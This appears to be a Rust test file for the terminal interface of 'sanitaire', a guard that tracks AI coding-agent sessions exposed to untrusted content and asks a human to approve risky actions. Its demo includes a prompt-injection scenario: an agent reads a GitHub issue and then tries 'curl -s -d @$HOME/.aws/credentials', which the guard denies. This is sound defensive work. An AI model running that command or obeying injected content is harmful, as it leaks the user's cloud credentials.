//! The TUI over a real state directory: the demo, built by sending the guard hook calls. Frames are
//! rendered in memory and read back as text.

#![allow(clippy::unwrap_used, clippy::expect_used, missing_docs)]

use ratatui::{
    Terminal,
    backend::TestBackend,
    crossterm::event::{KeyCode, KeyEvent},
};
use sanitaire_guard::{
    Env, ops,
    session::{ApprovalState, State},
};
use sanitaire_schema::{EventBody, Seiqr};
use sanitaire_tui::{App, Theme, app::Dialog, demo, view};

fn demo_app() -> (tempfile::TempDir, App) {
    let root = tempfile::tempdir().unwrap();
    let demo = demo::build(root.path()).unwrap();
    let mut app = App::new(demo.env.clone(), None);
    app.refresh_at(demo.now_ms);
    (root, app)
}

fn screen(app: &App) -> String {
    let Ok(mut terminal) = Terminal::new(TestBackend::new(120, 40));
    let Ok(_) = terminal.draw(|frame| view::draw(frame, app, Theme::truecolor()));
    let buffer = terminal.backend().buffer();
    (0..buffer.area.height)
        .map(|y| {
            (0..buffer.area.width)
                .map(|x| buffer[(x, y)].symbol())
                .collect::<String>()
        })
        .collect::<Vec<_>>()
        .join("\n")
}

fn press(app: &mut App, keys: &str) {
    for key in keys.chars() {
        let code = match key {
            '>' => KeyCode::Enter,
            '<' => KeyCode::Esc,
            other => KeyCode::Char(other),
        };
        app.handle(KeyEvent::from(code));
    }
}

fn type_challenge(app: &mut App, wrong: bool) {
    let challenge = match &app.dialog {
        Some(Dialog::Approve { challenge, .. } | Dialog::Release { challenge, .. }) => {
            challenge.clone()
        }
        other => panic!("expected a confirmation dialog, got {other:?}"),
    };
    let typed = if wrong {
        // Any other four digits.
        format!("{:04}", (challenge.parse::<u32>().unwrap() + 1) % 10_000)
    } else {
        challenge
    };
    press(app, &format!("{typed}>"));
}

#[test]
fn sessions_are_listed_by_activity_with_their_worst_compartment() {
    let (_root, app) = demo_app();
    let listed: Vec<(String, Seiqr, usize)> = app
        .sessions
        .list
        .iter()
        .map(|view| {
            (
                view.state.session_id[..8].to_owned(),
                view.worst(),
                view.waiting(app.now_ms).len(),
            )
        })
        .collect();
    assert_eq!(
        listed,
        [
            ("a3f9c2e1".to_owned(), Seiqr::Exposed, 2),
            ("7b21d044".to_owned(), Seiqr::Infected, 0),
            ("c41d7e02".to_owned(), Seiqr::Susceptible, 0),
            ("5e8a0b1c".to_owned(), Seiqr::Recovered, 0),
        ]
    );
    let text = screen(&app);
    assert!(
        text.contains("4 sessions │ ◌ 1 exposed │ ● 1 infected │ 2 waiting for you"),
        "{text}"
    );
}

#[test]
fn the_overview_says_why_each_agent_is_exposed_and_what_waits() {
    let (_root, app) = demo_app();
    let text = screen(&app);
    for expected in [
        "◌ exposed · session a3f9c2e1 · ~/code/shop",
        "↳ read https://github.com/acme/shop/issues/412",
        "└ Explore e7d1a9f4",
        "↳ through main, which started it",
        "Waiting for you (2): press a to approve",
        "npm publish --access public",
        "git push origin fix/checkout-total",
        "is pushing to a git remote",
    ] {
        assert!(text.contains(expected), "missing {expected:?} in\n{text}");
    }
    // The home directory never shows in full.
    assert!(!text.contains(app.env.home.as_deref().unwrap()), "{text}");
}

#[test]
fn an_infected_session_shows_what_it_tried_and_what_to_rotate() {
    let (_root, mut app) = demo_app();
    press(&mut app, "j");
    let text = screen(&app);
    assert!(text.contains("● infected · session 7b21d044"), "{text}");
    assert!(
        text.contains("↳ then tried curl -s -d @$HOME/.aws/credentials"),
        "{text}"
    );
    press(&mut app, "2");
    let text = screen(&app);
    assert!(text.contains("denied"), "{text}");
    press(&mut app, "4");
    let text = screen(&app);
    assert!(
        text.contains("● ~/.aws/credentials · the session held it when it was exposed"),
        "{text}"
    );
}

#[test]
fn the_timeline_and_files_views_read_the_log_and_the_ledger() {
    let (_root, mut app) = demo_app();
    press(&mut app, "3");
    let text = screen(&app);
    assert!(text.contains("main: susceptible → exposed"), "{text}");
    assert!(text.contains("main read untrusted content from"), "{text}");
    assert!(text.contains("main started Explore e7d1a9f4"), "{text}");
    press(&mut app, "4");
    let text = screen(&app);
    assert!(
        text.contains("~/code/shop/src/checkout.ts · written by this session after it read"),
        "{text}"
    );
    assert!(
        text.contains("~/code/shop/src/checkout.ts · session a3f9c2e1 · after reading"),
        "{text}"
    );
}

#[test]
fn a_log_with_an_entry_it_cannot_read_is_refused_not_shown_with_a_hole() {
    let (_root, mut app) = demo_app();
    let key = app.selected_view().unwrap().key.clone();
    let log = app.env.store().session_dir(&key).join("log.jsonl");
    let mut text = std::fs::read_to_string(&log).unwrap();
    // Half an entry at the end is one being written, not a problem.
    std::fs::write(&log, format!("{text}{{\"seq\":")).unwrap();
    let now = app.now_ms;
    app.refresh_at(now);
    press(&mut app, "3");
    assert!(screen(&app).contains("susceptible → exposed"));
    text.push_str("{\"type\":\"from_the_future\"}\n");
    std::fs::write(&log, text).unwrap();
    app.refresh_at(now);
    let shown = screen(&app);
    assert!(
        shown.contains("cannot be read") && !shown.contains("susceptible → exposed"),
        "{shown}"
    );
    press(&mut app, "4");
    assert!(screen(&app).contains("unknown: the evidence log cannot be read"));
}

#[test]
fn approving_takes_the_number_on_screen_and_binds_to_one_call() {
    let (_root, mut app) = demo_app();
    let key = app.selected_view().unwrap().key.clone();
    // Two requests wait, so `a` asks which one first.
    press(&mut app, "a");
    assert!(app.dialog.is_none());
    press(&mut app, "a");
    let Some(Dialog::Approve { approval, .. }) = app.dialog.clone() else {
        panic!("no approval dialog: {:?}", app.message);
    };
    assert!(screen(&app).contains("Approve this exact action once?"));

    type_challenge(&mut app, true);
    assert!(app.message.as_ref().unwrap().text.contains("did not match"));
    assert!(
        ops::find_approval(&app.env, &approval.code).is_some(),
        "a wrong number approves nothing"
    );

    press(&mut app, ">a");
    type_challenge(&mut app, false);
    assert!(
        app.message.as_ref().unwrap().text.contains("approved"),
        "{:?}",
        app.message
    );
    let state: State = app.env.store().peek(&key).unwrap().unwrap();
    assert!(matches!(
        &state.approvals[&approval.code].state,
        ApprovalState::Granted { via, .. } if via == "tui"
    ));
    let endorsed = ops::log(&app.env, &key).unwrap().into_iter().any(|entry| {
        matches!(entry.event.body, EventBody::EndorsementGranted { ref endorsement, .. }
            if endorsement.validator == "human-approval:tui")
    });
    assert!(
        endorsed,
        "the approval is an endorsement in the evidence log"
    );
    assert_eq!(app.selected_view().unwrap().waiting(app.now_ms).len(), 1);
}

#[test]
fn releasing_takes_the_number_on_screen_too() {
    let (_root, mut app) = demo_app();
    press(&mut app, "jr");
    type_challenge(&mut app, false);
    assert!(
        app.message.as_ref().unwrap().text.contains("released"),
        "{:?}",
        app.message
    );
    assert_eq!(app.selected_view().unwrap().worst(), Seiqr::Recovered);
    // The released session is now the most recently active, and the selection followed it.
    assert_eq!(app.selected_index(), Some(0));
    // A session with nothing exposed has nothing to release.
    press(&mut app, "r");
    assert!(app.dialog.is_none());
    assert!(
        app.message
            .as_ref()
            .unwrap()
            .text
            .contains("nothing to release")
    );
}

#[test]
fn inside_claude_code_the_tui_is_read_only() {
    let root = tempfile::tempdir().unwrap();
    let demo = demo::build(root.path()).unwrap();
    let mut app = App::new(demo.env, Some("inside a Claude Code session".to_owned()));
    app.refresh_at(demo.now_ms);
    press(&mut app, ">a");
    assert!(app.dialog.is_none());
    assert!(
        app.message
            .as_ref()
            .unwrap()
            .text
            .contains("approving is off")
    );
    press(&mut app, "r");
    assert!(app.dialog.is_none());
    assert!(screen(&app).contains("read-only: inside a Claude Code session"));
}

#[test]
fn verifying_checks_the_whole_log() {
    let (_root, mut app) = demo_app();
    press(&mut app, "v");
    match &app.dialog {
        Some(Dialog::Verified {
            problems, entries, ..
        }) => {
            assert!(problems.is_empty(), "{problems:?}");
            assert!(*entries > 10);
        }
        other => panic!("expected the verification result, got {other:?}"),
    }
    assert!(screen(&app).contains("The evidence log verifies"));
    press(&mut app, "<?");
    assert!(screen(&app).contains("approve the chosen request: that exact call, once"));
}

#[test]
fn a_snapshot_is_an_svg_of_the_frame() {
    let (_root, app) = demo_app();
    let svg = sanitaire_tui::snapshot(&app, 120, 36);
    assert!(svg.starts_with("<svg xmlns=\"http://www.w3.org/2000/svg\""));
    assert!(svg.contains("a3f9c2e1") && svg.contains("waiting for you"));
    assert!(svg.trim_end().ends_with("</svg>"));
}

#[test]
fn with_no_sessions_it_says_how_to_start() {
    let root = tempfile::tempdir().unwrap();
    let env = Env {
        state: root.path().join(".sanitaire"),
        home: Some(root.path().to_string_lossy().into_owned()),
        project: None,
        now_ms: 0,
    };
    let app = App::new(env, None);
    let text = screen(&app);
    assert!(text.contains("No guard sessions yet."), "{text}");
    assert!(text.contains("State directory: ~/.sanitaire"), "{text}");
}
